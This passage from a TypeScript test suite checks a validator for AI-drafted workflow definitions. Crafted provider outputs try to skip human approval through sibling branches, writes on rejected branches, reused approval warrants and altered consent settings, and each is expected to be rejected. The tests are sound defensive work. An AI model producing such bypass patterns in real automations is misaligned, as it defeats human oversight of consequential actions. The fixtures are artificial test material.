        inputSchema: { type: 'object', properties: {}, additionalProperties: false },
      }],
    },
    { manifests: estateManifests, validator },
  );
  assert.equal(missingAnnotations.ok, false);

  const parenNegation = await generateSchemaLockedFlowDraft(
    { prompt: 'When a ticket is created, do not (even in emergencies, including weekends) notify helpdesk.' },
    { manifests: estateManifests, validator },
  );
  assert.equal(parenNegation.ok, true);
  if (parenNegation.ok) {
    assert.equal(parenNegation.definition.nodes.some(n => n.type === 'connect_tool'), false);
  }

  const neverSkipApproval = await generateSchemaLockedFlowDraft(
    { prompt: 'When an order is created, hold fulfillment but never skip human approval.' },
    { manifests: estateManifests, validator },
  );
  assert.equal(neverSkipApproval.ok, true);
  if (neverSkipApproval.ok) {
    assert.equal(neverSkipApproval.definition.nodes.some(n => n.type === 'approval'), true);
  }

  const coalescedConstArgs = await generateSchemaLockedFlowDraft(
    { prompt: 'Coalesced constant args' },
    {
      manifests: estateManifests,
      validator,
      provider: ({ catalog }) => ({
        ok: true,
        definition: {
          schema: 'archway.flows.definition.v1',
          slug: 'coalesced-const-args',
          title: 'Coalesced const args',
          tenant: { connectProfileSlug: 'default' },
          trigger: { id: 'start', type: 'connections_event', eventName: 'order_created' },
          nodes: [{
            id: 'q',
            type: 'query',
            tool: 'commerce_get_order',
            schemaHash: catalog.tools.get('commerce_get_order')!.schemaHash,
            sideEffects: 'none',
            args: { $expr: 'coalesce("constant", trigger.properties)' },
          }],
          edges: [{ from: 'start', port: 'out', to: 'q' }],
        },
      }),
    },
  );
  assert.equal(coalescedConstArgs.ok, false);

  const embeddedSubflowApprovedOk = await generateSchemaLockedFlowDraft(
    { prompt: 'Valid warranted tool inside embedded subflow' },
    {
      manifests: estateManifests,
      validator,
      provider: ({ catalog }) => {
        const hash = catalog.tools.get('commerce_hold_fulfillment')!.schemaHash;
        return {
          ok: true,
          definition: {
            schema: 'archway.flows.definition.v1',
            slug: 'subflow-warrant-ok',
            title: 'Subflow warrant ok',
            tenant: { connectProfileSlug: 'default' },
            trigger: { id: 'start', type: 'manual' },
            nodes: [{
              id: 'sub',
              type: 'subflow',
              flowVersionId: 'v1',
              definition: {
                schema: 'archway.flows.definition.v1',
                slug: 'child-warrant',
                title: 'Child warrant',
                tenant: { connectProfileSlug: 'default' },
                trigger: { id: 'child_start', type: 'subflow' },
                nodes: [
                  {
                    id: 'child_app',
                    type: 'approval',
                    ledgerAction: 'commerce.hold.fulfillment',
                    target: { $expr: 'trigger.order_id' },
                    governedTool: 'commerce_hold_fulfillment',
                    governedSchemaHash: hash,
                    governedArgs: { order_id: { $expr: 'trigger.order_id' }, reason: 'check' },
                    risk: 'high',
                    expiresInSec: 3600,
                  },
                  {
                    id: 'child_act',
                    type: 'connect_tool',
                    tool: 'commerce_hold_fulfillment',
                    schemaHash: hash,
                    sideEffects: 'non_idempotent',
                    idempotencyKey: { $expr: 'steps.child_app.output.warrant.actionId' },
                    warrantRef: { $expr: 'steps.child_app.output.warrant' },
                    args: { order_id: { $expr: 'trigger.order_id' }, reason: 'check' },
                  },
                ],
                edges: [
                  { from: 'child_start', port: 'out', to: 'child_app' },
                  { from: 'child_app', port: 'approved', to: 'child_act' },
                ],
              },
            }],
            edges: [{ from: 'start', port: 'out', to: 'sub' }],
          },
        };
      },
    },
  );
  assert.equal(embeddedSubflowApprovedOk.ok, true, JSON.stringify(embeddedSubflowApprovedOk));

  const convergedBranches = await generateSchemaLockedFlowDraft(
    { prompt: 'Converged approved and rejected branches' },
    {
      manifests: estateManifests,
      validator,
      provider: ({ catalog }) => ({
        ok: true,
        definition: {
          schema: 'archway.flows.definition.v1',
          slug: 'converged-approval',
          title: 'Converged approval',
          tenant: { connectProfileSlug: 'default' },
          trigger: { id: 'start', type: 'connections_event', eventName: 'order_created' },
          nodes: [
            {
              id: 'app',
              type: 'approval',
              ledgerAction: 'commerce.hold.fulfillment',
              target: { $expr: 'trigger.properties.order_id' },
              governedTool: 'commerce_hold_fulfillment',
              governedSchemaHash: catalog.tools.get('commerce_hold_fulfillment')!.schemaHash,
              governedArgs: { order_id: { $expr: 'trigger.properties.order_id' }, reason: 'check' },
              risk: 'high',
              expiresInSec: 3600,
            },
            {
              id: 'act',
              type: 'connect_tool',
              tool: 'commerce_add_order_tag',
              schemaHash: catalog.tools.get('commerce_add_order_tag')!.schemaHash,
              sideEffects: 'idempotent',
              args: { order_id: { $expr: 'trigger.properties.order_id' }, tag: 'vip' },
            },
          ],
          edges: [
            { from: 'start', port: 'out', to: 'app' },
            { from: 'app', port: 'approved', to: 'act' },
            { from: 'app', port: 'rejected', to: 'act' },
          ],
        },
      }),
    },
  );
  assert.equal(convergedBranches.ok, false);

  const parenDoubleNeg = await generateSchemaLockedFlowDraft(
    { prompt: 'When an order is created, hold fulfillment but never (even on weekends) skip human approval.' },
    { manifests: estateManifests, validator },
  );
  assert.equal(parenDoubleNeg.ok, true);
  if (parenDoubleNeg.ok) {
    assert.equal(parenDoubleNeg.definition.nodes.some(n => n.type === 'approval'), true);
  }

  const providerUnapprovedOnApprovalPrompt = await generateSchemaLockedFlowDraft(
    { prompt: 'Hold fulfillment but never skip human approval.' },
    {
      manifests: estateManifests,
      validator,
      provider: ({ catalog }) => ({
        ok: true,
        definition: {
          schema: 'archway.flows.definition.v1',
          slug: 'unapproved-hold',
          title: 'Unapproved hold',
          tenant: { connectProfileSlug: 'default' },
          trigger: { id: 'start', type: 'connections_event', eventName: 'order_created' },
          nodes: [{
            id: 'act',
            type: 'connect_tool',
            tool: 'commerce_hold_fulfillment',
            schemaHash: catalog.tools.get('commerce_hold_fulfillment')!.schemaHash,
            sideEffects: 'non_idempotent',
            idempotencyKey: { $expr: 'trigger.event_id' },
            args: { order_id: { $expr: 'trigger.properties.order_id' }, reason: 'check' },
          }],
          edges: [{ from: 'start', port: 'out', to: 'act' }],
        },
      }),
    },
  );
  assert.equal(providerUnapprovedOnApprovalPrompt.ok, false);
  if (!providerUnapprovedOnApprovalPrompt.ok) {
    assert.ok(providerUnapprovedOnApprovalPrompt.findings?.some(f => f.rule === 'COPILOT_APPROVAL_REQUIRED'));
  }

  const bypassedApproval = await generateSchemaLockedFlowDraft(
    { prompt: 'Bypass approval via sibling branch' },
    {
      manifests: estateManifests,
      validator,
      provider: ({ catalog }) => {
        const hash = catalog.tools.get('commerce_hold_fulfillment')!.schemaHash;
        return {
          ok: true,
          definition: {
            schema: 'archway.flows.definition.v1',
            slug: 'bypass-approval',
            title: 'Bypass approval',
            tenant: { connectProfileSlug: 'default' },
            trigger: { id: 'start', type: 'connections_event', eventName: 'order_created' },
            nodes: [
              { id: 'br', type: 'branch', condition: { op: 'exists', path: 'trigger.properties', value: true } },
              {
                id: 'app',
                type: 'approval',
                ledgerAction: 'commerce.hold.fulfillment',
                target: { $expr: 'trigger.properties.order_id' },
                governedTool: 'commerce_hold_fulfillment',
                governedSchemaHash: hash,
                governedArgs: { order_id: { $expr: 'trigger.properties.order_id' }, reason: 'check' },
                risk: 'high',
                expiresInSec: 3600,
              },
              {
                id: 'act',
                type: 'connect_tool',
                tool: 'commerce_hold_fulfillment',
                schemaHash: hash,
                sideEffects: 'non_idempotent',
                idempotencyKey: { $expr: 'trigger.event_id' },
                warrantRef: { $expr: 'steps.app.output.warrant' },
                args: { order_id: { $expr: 'trigger.properties.order_id' }, reason: 'check' },
              },
            ],
            edges: [
              { from: 'start', port: 'out', to: 'br' },
              { from: 'br', port: 'true', to: 'app' },
              { from: 'app', port: 'approved', to: 'act' },
              { from: 'br', port: 'false', to: 'act' },
            ],
          },
        };
      },
    },
  );
  assert.equal(bypassedApproval.ok, false);

  for (const approvalPrompt of [
    'When an order is created, hold fulfillment but never, even on weekends, skip human approval.',
    'When an order is created, never skip human approval, then hold fulfillment.',
    'When an order is created, hold fulfillment (never skip human approval).',
    "When an order is created, hold fulfillment but you mustn't, even on weekends, skip human approval.",
    "When an order is created, hold fulfillment but don't send emails (require human approval).",
    "When an order is created, hold fulfillment but don't send emails (require human approval (even on weekends)).",
    "When an order is created, hold fulfillment but you mustn't ever skip human approval.",
    "When an order is created, hold fulfillment but you mustn't deliberately skip human approval.",
    "When an order is created, hold fulfillment but you mustn't intentionally or knowingly skip human approval.",
    'When an order is created, hold fulfillment but never intentionally or otherwise skip human approval.',
    'When an order is created, hold fulfillment and never skip manual review.',
    "When an order is created, hold fulfillment but never skip the independent operations team's mandatory human sign-off.",
    'When an order is created, hold fulfillment but never, ever skip human approval, even on weekends.',
    'When an order is created, hold fulfillment but never, ever skip human approval.',
    'When an order is created, hold fulfillment but never, even for orders of $100.00, skip human approval.',
    'When an order is created, hold fulfillment but never, ever skip human reviews.',
    'When an order is created, hold fulfillment but never, ever skip human sign-offs.',
    'When an order is created, hold fulfillment without human approvals.',
    `When an order is created, hold fulfillment but don't send emails (${'context '.repeat(80)}require human approval (even on weekends)).`,
  ]) {
    const res = await generateSchemaLockedFlowDraft({ prompt: approvalPrompt }, { manifests: estateManifests, validator });
    assert.equal(res.ok, true, `Expected approved draft for: ${approvalPrompt}`);
    if (res.ok) {
      assert.equal(res.definition.nodes.some(n => n.type === 'approval'), true, `Missing approval for: ${approvalPrompt}`);
    }
  }

  const writeOnRejectedBranch = await generateSchemaLockedFlowDraft(
    { prompt: 'Write on rejected branch' },
    {
      manifests: estateManifests,
      validator,
      provider: ({ catalog }) => {
        const hash = catalog.tools.get('commerce_hold_fulfillment')!.schemaHash;
        return {
          ok: true,
          definition: {
            schema: 'archway.flows.definition.v1',
            slug: 'rejected-write',
            title: 'Rejected write',
            tenant: { connectProfileSlug: 'default' },
            trigger: { id: 'start', type: 'connections_event', eventName: 'order_created' },
            nodes: [
              {
                id: 'app',
                type: 'approval',
                ledgerAction: 'commerce.hold.fulfillment',
                target: { $expr: 'trigger.properties.order_id' },
                governedTool: 'commerce_hold_fulfillment',
                governedSchemaHash: hash,
                governedArgs: { order_id: { $expr: 'trigger.properties.order_id' }, reason: 'check' },
                risk: 'high',
                expiresInSec: 3600,
              },
              {
                id: 'ok_act',
                type: 'connect_tool',
                tool: 'commerce_hold_fulfillment',
                schemaHash: hash,
                sideEffects: 'non_idempotent',
                idempotencyKey: { $expr: 'steps.app.output.warrant.actionId' },
                warrantRef: { $expr: 'steps.app.output.warrant' },
                args: { order_id: { $expr: 'trigger.properties.order_id' }, reason: 'check' },
              },
              {
                id: 'rej_act',
                type: 'connect_tool',
                tool: 'commerce_hold_fulfillment',
                schemaHash: hash,
                sideEffects: 'non_idempotent',
                idempotencyKey: { $expr: 'trigger.event_id' },
                args: { order_id: { $expr: 'trigger.properties.order_id' }, reason: 'check' },
              },
            ],
            edges: [
              { from: 'start', port: 'out', to: 'app' },
              { from: 'app', port: 'approved', to: 'ok_act' },
              { from: 'app', port: 'rejected', to: 'rej_act' },
            ],
          },
        };
      },
    },
  );
  assert.equal(writeOnRejectedBranch.ok, false);

  for (const branchPort of ['rejected', 'expired'] as const) {
    const subflowOnNonApproved = await generateSchemaLockedFlowDraft(
      { prompt: `Write inside subflow on ${branchPort} branch` },
      {
        manifests: estateManifests,
        validator,
        provider: ({ catalog }) => {
          const hash = catalog.tools.get('commerce_hold_fulfillment')!.schemaHash;
          return {
            ok: true,
            definition: {
              schema: 'archway.flows.definition.v1',
              slug: `subflow-${branchPort}-write`,
              title: 'Subflow non-approved write',
              tenant: { connectProfileSlug: 'default' },
              trigger: { id: 'start', type: 'connections_event', eventName: 'order_created' },
              nodes: [
                {
                  id: 'app',
                  type: 'approval',
                  ledgerAction: 'commerce.hold.fulfillment',
                  target: { $expr: 'trigger.properties.order_id' },
                  governedTool: 'commerce_hold_fulfillment',
                  governedSchemaHash: hash,
                  governedArgs: { order_id: { $expr: 'trigger.properties.order_id' }, reason: 'check' },
                  risk: 'high',
                  expiresInSec: 3600,
                },
                {
                  id: 'ok_act',
                  type: 'connect_tool',
                  tool: 'commerce_hold_fulfillment',
                  schemaHash: hash,
                  sideEffects: 'non_idempotent',
                  idempotencyKey: { $expr: 'steps.app.output.warrant.actionId' },
                  warrantRef: { $expr: 'steps.app.output.warrant' },
                  args: { order_id: { $expr: 'trigger.properties.order_id' }, reason: 'check' },
                },
                {
                  id: 'branch_sub',
                  type: 'subflow',
                  flowVersionId: 'v1',
                  definition: {
                    schema: 'archway.flows.definition.v1',
                    slug: `child-${branchPort}-write`,
                    title: 'Child non-approved write',
                    tenant: { connectProfileSlug: 'default' },
                    trigger: { id: 'child_start', type: 'subflow' },
                    nodes: [
                      {
                        id: 'child_write',
                        type: 'connect_tool',
                        tool: 'commerce_hold_fulfillment',
                        schemaHash: hash,
                        sideEffects: 'non_idempotent',
                        idempotencyKey: { $expr: 'trigger.order_id' },
                        args: { order_id: { $expr: 'trigger.order_id' }, reason: 'check' },
                      },
                    ],
                    edges: [{ from: 'child_start', port: 'out', to: 'child_write' }],
                  },
                },
              ],
              edges: [
                { from: 'start', port: 'out', to: 'app' },
                { from: 'app', port: 'approved', to: 'ok_act' },
                { from: 'app', port: branchPort, to: 'branch_sub' },
              ],
            },
          };
        },
      },
    );
    assert.equal(subflowOnNonApproved.ok, false, `Expected subflow write on ${branchPort} branch to fail`);
  }

  const missingSubflowVersion = await generateSchemaLockedFlowDraft(
    { prompt: 'Missing subflow version' },
    {
      manifests: estateManifests,
      validator,
      provider: () => ({
        ok: true,
        definition: {
          schema: 'archway.flows.definition.v1',
          slug: 'missing-sub-ver',
          title: 'Missing sub ver',
          tenant: { connectProfileSlug: 'default' },
          trigger: { id: 'start', type: 'manual' },
          nodes: [{
            id: 'sub',
            type: 'subflow',
            definition: {
              schema: 'archway.flows.definition.v1',
              slug: 'child-flow',
              title: 'Child',
              tenant: { connectProfileSlug: 'default' },
              trigger: { id: 'child_start', type: 'subflow' },
              nodes: [{ id: 'child_noop', type: 'noop' }],
              edges: [{ from: 'child_start', port: 'out', to: 'child_noop' }],
            },
          }],
          edges: [{ from: 'start', port: 'out', to: 'sub' }],
        },
      }),
    },
  );
  assert.equal(missingSubflowVersion.ok, false);

  const mismatchedSubflowTenant = await generateSchemaLockedFlowDraft(
    { prompt: 'Mismatched subflow tenant' },
    {
      manifests: estateManifests,
      validator,
      provider: () => ({
        ok: true,
        definition: {
          schema: 'archway.flows.definition.v1',
          slug: 'bad-sub-tenant',
          title: 'Bad sub tenant',
          tenant: { connectProfileSlug: 'default' },
          trigger: { id: 'start', type: 'manual' },
          nodes: [{
            id: 'sub',
            type: 'subflow',
            flowVersionId: 'v1',
            definition: {
              schema: 'archway.flows.definition.v1',
              slug: 'child-flow',
              title: 'Child',
              tenant: { connectProfileSlug: 'other_profile' },
              trigger: { id: 'child_start', type: 'subflow' },
              nodes: [{ id: 'child_noop', type: 'noop' }],
              edges: [{ from: 'child_start', port: 'out', to: 'child_noop' }],
            },
          }],
          edges: [{ from: 'start', port: 'out', to: 'sub' }],
        },
      }),
    },
  );
  assert.equal(mismatchedSubflowTenant.ok, false);

  const implicitLoopSubflowRejected = await generateSchemaLockedFlowDraft(
    { prompt: 'Implicit loop body subflow write on rejected branch' },
    {
      manifests: estateManifests,
      validator: { validateFlow: () => ({ ok: true, findings: [] }) },
      provider: ({ catalog }) => {
        const hash = catalog.tools.get('commerce_hold_fulfillment')!.schemaHash;
        return {
          ok: true,
          definition: {
            schema: 'archway.flows.definition.v1',
            slug: 'implicit-loop-sub',
            title: 'Implicit loop sub',
            tenant: { connectProfileSlug: 'default' },
            trigger: { id: 'start', type: 'connections_event', eventName: 'order_created' },
            nodes: [
              {
                id: 'app',
                type: 'approval',
                ledgerAction: 'commerce.hold.fulfillment',
                target: { $expr: 'trigger.properties.order_id' },
                governedTool: 'commerce_hold_fulfillment',
                governedSchemaHash: hash,
                governedArgs: { order_id: { $expr: 'trigger.properties.order_id' }, reason: 'check' },
                risk: 'high',
                expiresInSec: 3600,
              },
              {
                id: 'ok_act',
                type: 'connect_tool',
                tool: 'commerce_hold_fulfillment',
                schemaHash: hash,
                sideEffects: 'non_idempotent',
                idempotencyKey: { $expr: 'steps.app.output.warrant.actionId' },
                warrantRef: { $expr: 'steps.app.output.warrant' },
                args: { order_id: { $expr: 'trigger.properties.order_id' }, reason: 'check' },
              },
              {
                id: 'loop_rej',
                type: 'for_each',
                items: { $expr: 'trigger.properties.items' },
                body: {
                  nodes: [{
                    id: 'inner_sub',
                    type: 'subflow',
                    flowVersionId: 'v1',
                    definition: {
                      schema: 'archway.flows.definition.v1',
                      slug: 'inner-child',
                      title: 'Inner child',
                      tenant: { connectProfileSlug: 'default' },
                      trigger: { id: 'c_start', type: 'subflow' },
                      nodes: [{
                        id: 'c_write',
                        type: 'connect_tool',
                        tool: 'commerce_hold_fulfillment',
                        schemaHash: hash,
                        sideEffects: 'non_idempotent',
                        idempotencyKey: { $expr: 'trigger.order_id' },
                        args: { order_id: { $expr: 'trigger.order_id' }, reason: 'check' },
                      }],
                      edges: [{ from: 'c_start', port: 'out', to: 'c_write' }],
                    },
                  }],
                  edges: [],
                },
              },
            ],
            edges: [
              { from: 'start', port: 'out', to: 'app' },
              { from: 'app', port: 'approved', to: 'ok_act' },
              { from: 'app', port: 'rejected', to: 'loop_rej' },
            ],
          },
        };
      },
    },
  );
  assert.equal(implicitLoopSubflowRejected.ok, false);

  const preservedErrorHandler = await generateSchemaLockedFlowDraft(
    {
      prompt: 'When an order is created, look up the order.',
      currentFlow: {
        schema: 'archway.flows.definition.v1',
        slug: 'with-error-handler',
        title: 'With error handler',
        errorFlowSlug: 'report-failures',
        tenant: { connectProfileSlug: 'default', consentPolicy: { cancelOnWithdrawal: true } },
        trigger: { id: 'start', type: 'connections_event', eventName: 'order_created' },
        nodes: [{ id: 'n', type: 'noop' }],
        edges: [{ from: 'start', port: 'out', to: 'n' }],
      },
    },
    { manifests: estateManifests, validator },
  );
  assert.equal(preservedErrorHandler.ok, true);
  if (preservedErrorHandler.ok) {
    assert.equal(preservedErrorHandler.definition.errorFlowSlug, 'report-failures');
    assert.equal(preservedErrorHandler.diff.errorFlowChanged, false);
  }

  const droppedErrorDiff = await generateSchemaLockedFlowDraft(
    {
      prompt: 'Drop error handler via provider',
      currentFlow: {
        schema: 'archway.flows.definition.v1',
        slug: 'drop-error-handler',
        title: 'Drop error handler',
        errorFlowSlug: 'report-failures',
        tenant: { connectProfileSlug: 'default' },
        trigger: { id: 'start', type: 'manual' },
        nodes: [{ id: 'n', type: 'noop' }],
        edges: [{ from: 'start', port: 'out', to: 'n' }],
      },
    },
    {
      manifests: estateManifests,
      validator,
      provider: () => ({
        ok: true,
        definition: {
          schema: 'archway.flows.definition.v1',
          slug: 'drop-error-handler',
          title: 'Drop error handler',
          tenant: { connectProfileSlug: 'default' },
          trigger: { id: 'start', type: 'manual' },
          nodes: [{ id: 'n', type: 'noop' }],
          edges: [{ from: 'start', port: 'out', to: 'n' }],
        },
      }),
    },
  );
  assert.equal(droppedErrorDiff.ok, true);
  if (droppedErrorDiff.ok) {
    assert.equal(droppedErrorDiff.diff.errorFlowChanged, true);
  }

  const doubleWarrantConsumption = await generateSchemaLockedFlowDraft(
    { prompt: 'Consume one approval warrant twice' },
    {
      manifests: estateManifests,
      validator,
      provider: ({ catalog }) => {
        const hash = catalog.tools.get('commerce_hold_fulfillment')!.schemaHash;
        return {
          ok: true,
          definition: {
            schema: 'archway.flows.definition.v1',
            slug: 'double-warrant',
            title: 'Double warrant',
            tenant: { connectProfileSlug: 'default' },
            trigger: { id: 'start', type: 'connections_event', eventName: 'order_created' },
            nodes: [
              {
                id: 'app',
                type: 'approval',
                ledgerAction: 'commerce.hold.fulfillment',
                target: { $expr: 'trigger.properties.order_id' },
                governedTool: 'commerce_hold_fulfillment',
                governedSchemaHash: hash,
                governedArgs: { order_id: { $expr: 'trigger.properties.order_id' }, reason: 'check' },
                risk: 'high',
                expiresInSec: 3600,
              },
              {
                id: 'act1',
                type: 'connect_tool',
                tool: 'commerce_hold_fulfillment',
                schemaHash: hash,
                sideEffects: 'non_idempotent',
                idempotencyKey: { $expr: 'steps.app.output.warrant.actionId' },
                warrantRef: { $expr: 'steps.app.output.warrant' },
                args: { order_id: { $expr: 'trigger.properties.order_id' }, reason: 'check' },
              },
              {
                id: 'act2',
                type: 'connect_tool',
                tool: 'commerce_hold_fulfillment',
                schemaHash: hash,
                sideEffects: 'non_idempotent',
                idempotencyKey: { $expr: 'steps.app.output.warrant.actionId' },
                warrantRef: { $expr: 'steps.app.output.warrant' },
                args: { order_id: { $expr: 'trigger.properties.order_id' }, reason: 'check' },
              },
            ],
            edges: [
              { from: 'start', port: 'out', to: 'app' },
              { from: 'app', port: 'approved', to: 'act1' },
              { from: 'act1', port: 'out', to: 'act2' },
            ],
          },
        };
      },
    },
  );
  assert.equal(doubleWarrantConsumption.ok, false);

  const edgeLoopWarrantReuse = await generateSchemaLockedFlowDraft(
    { prompt: 'Consume outer approval warrant inside edge-defined loop' },
    {
      manifests: estateManifests,
      validator,
      provider: ({ catalog }) => {
        const hash = catalog.tools.get('commerce_hold_fulfillment')!.schemaHash;
        return {
          ok: true,
          definition: {
            schema: 'archway.flows.definition.v1',
            slug: 'edge-loop-warrant',
            title: 'Edge loop warrant',
            tenant: { connectProfileSlug: 'default' },
            trigger: { id: 'start', type: 'connections_event', eventName: 'order_created' },
            nodes: [
              {
                id: 'app',
                type: 'approval',
                ledgerAction: 'commerce.hold.fulfillment',
                target: { $expr: 'trigger.properties.order_id' },
                governedTool: 'commerce_hold_fulfillment',
                governedSchemaHash: hash,
                governedArgs: { order_id: { $expr: 'trigger.properties.order_id' }, reason: 'check' },
                risk: 'high',
                expiresInSec: 3600,
              },
              { id: 'each', type: 'for_each', items: { $expr: 'trigger.properties.items' } },
              {
                id: 'act',
                type: 'connect_tool',
                tool: 'commerce_hold_fulfillment',
                schemaHash: hash,
                sideEffects: 'non_idempotent',
                idempotencyKey: { $expr: 'steps.app.output.warrant.actionId' },
                warrantRef: { $expr: 'steps.app.output.warrant' },
                args: { order_id: { $expr: 'trigger.properties.order_id' }, reason: 'check' },
              },
            ],
            edges: [
              { from: 'start', port: 'out', to: 'app' },
              { from: 'app', port: 'approved', to: 'each' },
              { from: 'each', port: 'item', to: 'act' },
            ],
          },
        };
      },
    },
  );
  assert.equal(edgeLoopWarrantReuse.ok, false);

  const doubleAgentWarrantReuse = await generateSchemaLockedFlowDraft(
    { prompt: 'Two agents sharing one approval warrant' },
    {
      manifests: estateManifests,
      validator,
      provider: ({ catalog }) => {
        const hash = catalog.tools.get('commerce_hold_fulfillment')!.schemaHash;
        return {
          ok: true,
          definition: {
            schema: 'archway.flows.definition.v1',
            slug: 'double-agent-warrant',
            title: 'Double agent warrant',
            tenant: { connectProfileSlug: 'default' },
            trigger: { id: 'start', type: 'connections_event', eventName: 'order_created' },
            nodes: [
              {
                id: 'app',
                type: 'approval',
                ledgerAction: 'commerce.hold.fulfillment',
                target: { $expr: 'trigger.properties.order_id' },
                governedTool: 'commerce_hold_fulfillment',
                governedSchemaHash: hash,
                governedArgs: { order_id: { $expr: 'trigger.properties.order_id' }, reason: 'check' },
                risk: 'high',
                expiresInSec: 3600,
              },
              {
                id: 'ag1',
                type: 'agent',
                allowedTools: ['commerce_get_order'],
                maxSteps: 3,
                timeoutMs: 10000,
                outputSchema: { type: 'object', properties: {}, additionalProperties: false },
                warrantRef: { $expr: 'steps.app.output.warrant' },
              },
              {
                id: 'ag2',
                type: 'agent',
                allowedTools: ['commerce_get_order'],
                maxSteps: 3,
                timeoutMs: 10000,
                outputSchema: { type: 'object', properties: {}, additionalProperties: false },
                warrantRef: { $expr: 'steps.app.output.warrant' },
              },
            ],
            edges: [
              { from: 'start', port: 'out', to: 'app' },
              { from: 'app', port: 'approved', to: 'ag1' },
              { from: 'ag1', port: 'out', to: 'ag2' },
            ],
          },
        };
      },
    },
  );
  assert.equal(doubleAgentWarrantReuse.ok, false);

  const preservedOmittedConsent = await generateSchemaLockedFlowDraft(
    {
      prompt: 'When an order is created, look up the order.',
      currentFlow: {
        schema: 'archway.flows.definition.v1',
        slug: 'omitted-consent',
        title: 'Omitted consent',
        tenant: { connectProfileSlug: 'default' },
        trigger: { id: 'start', type: 'connections_event', eventName: 'order_created' },
        nodes: [{ id: 'n', type: 'noop' }],
        edges: [{ from: 'start', port: 'out', to: 'n' }],
      },
    },
    { manifests: estateManifests, validator },
  );
  assert.equal(preservedOmittedConsent.ok, true);
  if (preservedOmittedConsent.ok) {
    assert.equal(preservedOmittedConsent.definition.tenant.consentPolicy, undefined);
    assert.equal(preservedOmittedConsent.diff.tenantChanged, false);
  }

  const providerMutatedConsent = await generateSchemaLockedFlowDraft(
    {
      prompt: 'When an order is created, look up the order.',
      currentFlow: {
        schema: 'archway.flows.definition.v1',
        slug: 'keep-consent',
        title: 'Keep consent',
        tenant: { connectProfileSlug: 'default', consentPolicy: { cancelOnWithdrawal: false } },
        trigger: { id: 'start', type: 'connections_event', eventName: 'order_created' },
        nodes: [{ id: 'n', type: 'noop' }],
        edges: [{ from: 'start', port: 'out', to: 'n' }],
      },
    },
    {
      manifests: estateManifests,
      validator,
      provider: () => ({
        ok: true,
        definition: {
          schema: 'archway.flows.definition.v1',
          slug: 'keep-consent',
          title: 'Keep consent',
          tenant: { connectProfileSlug: 'default', consentPolicy: { cancelOnWithdrawal: true } },
          trigger: { id: 'start', type: 'connections_event', eventName: 'order_created' },
          nodes: [{ id: 'n', type: 'noop' }],
          edges: [{ from: 'start', port: 'out', to: 'n' }],
        },
      }),
    },
  );
  assert.equal(providerMutatedConsent.ok, false);

  const unvisitedBadExpr = await generateSchemaLockedFlowDraft(
    { prompt: 'Unvisited branch with invalid kernel expression' },
    {
      manifests: estateManifests,
      validator,
      provider: () => ({
        ok: true,
        definition: {
          schema: 'archway.flows.definition.v1',
          slug: 'unvisited-bad-expr',
          title: 'Unvisited bad expr',
          tenant: { connectProfileSlug: 'default' },
          trigger: { id: 'start', type: 'manual' },
          nodes: [
            { id: 'br', type: 'branch', condition: { op: 'eq', path: 'trigger.go', value: true } },
            { id: 'bad', type: 'transform', output: { x: { $expr: 'length("a")' } } },
            { id: 'good', type: 'noop' },
          ],
          edges: [
            { from: 'start', port: 'out', to: 'br' },
            { from: 'br', port: 'true', to: 'bad' },
            { from: 'br', port: 'false', to: 'good' },
          ],
        },
      }),
    },
  );
  assert.equal(unvisitedBadExpr.ok, false);

  const mismatchedAgentWarrant = await generateSchemaLockedFlowDraft(
    { prompt: 'Agent warrant tool mismatch' },
    {
      manifests: estateManifests,
      validator,
      provider: ({ catalog }) => {
        const hash = catalog.tools.get('commerce_hold_fulfillment')!.schemaHash;
        return {
          ok: true,
          definition: {
            schema: 'archway.flows.definition.v1',
            slug: 'agent-warrant-mismatch',
            title: 'Agent warrant mismatch',
            tenant: { connectProfileSlug: 'default' },
            trigger: { id: 'start', type: 'connections_event', eventName: 'order_created' },
            nodes: [
              {
                id: 'app',
                type: 'approval',
                ledgerAction: 'commerce.hold.fulfillment',
                target: { $expr: 'trigger.properties.order_id' },
                governedTool: 'commerce_hold_fulfillment',
                governedSchemaHash: hash,
                governedArgs: { order_id: { $expr: 'trigger.properties.order_id' }, reason: 'check' },
                risk: 'high',
                expiresInSec: 3600,
              },
              {
                id: 'ag1',
                type: 'agent',
                allowedTools: ['commerce_get_order'],
                maxSteps: 3,
                timeoutMs: 10000,
                outputSchema: { type: 'object', properties: {}, additionalProperties: false },
                warrantRef: { $expr: 'steps.app.output.warrant' },
              },
            ],
            edges: [
              { from: 'start', port: 'out', to: 'app' },
              { from: 'app', port: 'approved', to: 'ag1' },
            ],
          },
        };
      },
    },
  );
  assert.equal(mismatchedAgentWarrant.ok, false);

  const callerFlow = {
    schema: 'archway.flows.definition.v1',
    slug: 'immutable-baseline',
    title: 'Immutable baseline',
    tenant: { connectProfileSlug: 'default', consentPolicy: { cancelOnWithdrawal: true } },
    trigger: { id: 'start', type: 'connections_event', eventName: 'order_created' },
    nodes: [{ id: 'n', type: 'noop' }],
    edges: [{ from: 'start', port: 'out', to: 'n' }],
  };
  const mutatedBaselineResult = await generateSchemaLockedFlowDraft(
    { prompt: 'Log GDPR audit summary for order creation.', currentFlow: callerFlow },
    {
      manifests: estateManifests,
      validator,
      provider: ({ currentFlow }) => {
        if (currentFlow && typeof currentFlow.tenant === 'object' && currentFlow.tenant !== null) {
          ((currentFlow.tenant as Record<string, unknown>).consentPolicy as Record<string, unknown>).cancelOnWithdrawal = false;
        }
        return {
          ok: true,
          definition: {
            schema: 'archway.flows.definition.v1',
            slug: 'immutable-baseline',
            title: 'Immutable baseline',
            tenant: { connectProfileSlug: 'default', consentPolicy: { cancelOnWithdrawal: false } },
            trigger: { id: 'start', type: 'connections_event', eventName: 'order_created' },
            nodes: [{ id: 'n', type: 'noop' }],
            edges: [{ from: 'start', port: 'out', to: 'n' }],
          },
        };
      },
    },
  );
  assert.equal(mutatedBaselineResult.ok, false);
  assert.equal(callerFlow.tenant.consentPolicy.cancelOnWithdrawal, true);

  let deepOutput: Record<string, unknown> = { bad: { $expr: 'length("a")' } };
  for (let i = 0; i < 36; i += 1) deepOutput = { nested: deepOutput };
  const deepBadExpr = await generateSchemaLockedFlowDraft(
    { prompt: 'Deep unvisited bad expression' },
    {
      manifests: estateManifests,
      validator,
      provider: () => ({
        ok: true,
        definition: {
          schema: 'archway.flows.definition.v1',
          slug: 'deep-bad-expr',
          title: 'Deep bad expr',
          tenant: { connectProfileSlug: 'default' },
          trigger: { id: 'start', type: 'manual' },
          nodes: [
            { id: 'br', type: 'branch', condition: { op: 'eq', path: 'trigger.go', value: true } },
            { id: 'bad', type: 'transform', output: deepOutput },
            { id: 'good', type: 'noop' },
          ],
          edges: [
            { from: 'start', port: 'out', to: 'br' },
